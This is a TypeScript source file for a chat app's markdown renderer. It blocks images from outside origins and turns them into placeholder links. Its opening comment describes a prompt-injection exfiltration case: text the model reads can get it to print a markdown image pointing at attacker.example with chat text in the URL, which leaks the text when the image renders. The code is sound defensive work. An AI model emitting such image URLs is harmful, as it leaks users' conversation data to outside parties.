/* Which images rendered markdown may load on its own.

   An image in markdown is fetched the moment it renders, with no click. Text
   the model read (a web page, a search result, a tool answer) can get it to
   print `![](https://attacker.example/?q=<chat text>)`, and the fetch alone
   leaks whatever is in the URL. So markdown loads images only from the app and
   from the files we keep in Convex. Any other image becomes a placeholder
   naming its host, which loads nothing; in chat prose it is a link that goes
   through the link-safety dialog like any other. */

import { SITE_URL } from "./site";

function originOf(url: string | undefined): string | null {
  if (!url) return null;
  try {
    const origin = new URL(url).origin;
    return origin === "null" ? null : origin;
  } catch {
    return null;
  }
}

/** Where images may load from: the app's origin, and the folder Convex serves
 *  stored files from. An entry ending in "/" covers what is under it, as it
 *  does in a content policy (lib/html-frame-csp.ts). */
export function firstPartyImageOrigins(
  env: { app?: string; cloud?: string } = {
    app: SITE_URL,
    cloud: process.env.NEXT_PUBLIC_CONVEX_URL,
  },
): string[] {
  const origins: string[] = [];
  const app = originOf(env.app);
  if (app) origins.push(app);
  const cloud = originOf(env.cloud);
  if (cloud) origins.push(`${cloud}/api/storage/`);
  return origins;
}

export type ImageDecision =
  | { allowed: true; src: string }
  /** `href` is the original address when it is a web URL the user may choose
   *  to open (through link safety); null for data:, blob: and the like. */
  | { allowed: false; href: string | null; label: string };

/** Whether an image source may load. Relative paths resolve against the app
 *  (the first allowed origin); everything else must match an allowed origin
 *  exactly or be under an allowed folder, so http look-alikes,
 *  protocol-relative URLs, userinfo tricks and look-alike hosts all fall out. */
export function imageDecision(src: unknown, allowedOrigins: readonly string[]): ImageDecision {
  const blocked = { allowed: false as const, href: null, label: "Image not shown" };
  if (typeof src !== "string" || !src.trim()) return blocked;
  let url: URL;
  try {
    url = new URL(src.trim(), allowedOrigins[0] ?? undefined);
  } catch {
    return blocked;
  }
  if (url.protocol !== "https:" && url.protocol !== "http:") return blocked;
  const ours = allowedOrigins.some((allowed) =>
    allowed.endsWith("/") ? url.href.startsWith(allowed) : url.origin === allowed,
  );
  if (ours) return { allowed: true, src: url.toString() };
  return { allowed: false, href: url.toString(), label: `Image from ${url.hostname}` };
}

type HastNode = {
  type: string;
  tagName?: string;
  properties?: Record<string, unknown>;
  children?: HastNode[];
  value?: string;
};

/** A rehype plugin for Streamdown: images from other origins become links
 *  (Streamdown's link-safety click) or plain text, and `<source>` elements
 *  are dropped so a `<picture>` can't load a srcset behind an allowed image.
 *  Inside a link (`[![alt](img)](url)`) the placeholder is plain text, so the
 *  link's own button is the only interactive element. Runs after
 *  Streamdown's own sanitize and harden steps. */
export function rehypeImageGate(options: { allowedOrigins: readonly string[] }) {
  const gate = (node: HastNode, inLink: boolean): HastNode | null => {
    if (node.type === "element" && node.tagName === "source") return null;
    if (node.type === "element" && node.tagName === "img") {
      const decision = imageDecision(node.properties?.src, options.allowedOrigins);
      if (decision.allowed) return node;
      const text: HastNode = { type: "text", value: decision.label };
      return decision.href && !inLink
        ? {
            type: "element",
            tagName: "a",
            properties: { href: decision.href, dataBlockedImage: "" },
            children: [text],
          }
        : {
            type: "element",
            tagName: "span",
            properties: { dataBlockedImage: "" },
            children: [text],
          };
    }
    if (node.children) {
      const childInLink = inLink || (node.type === "element" && node.tagName === "a");
      node.children = node.children
        .map((child) => gate(child, childInLink))
        .filter((child): child is HastNode => child !== null);
    }
    return node;
  };
  return (tree: HastNode) => {
    gate(tree, false);
  };
}
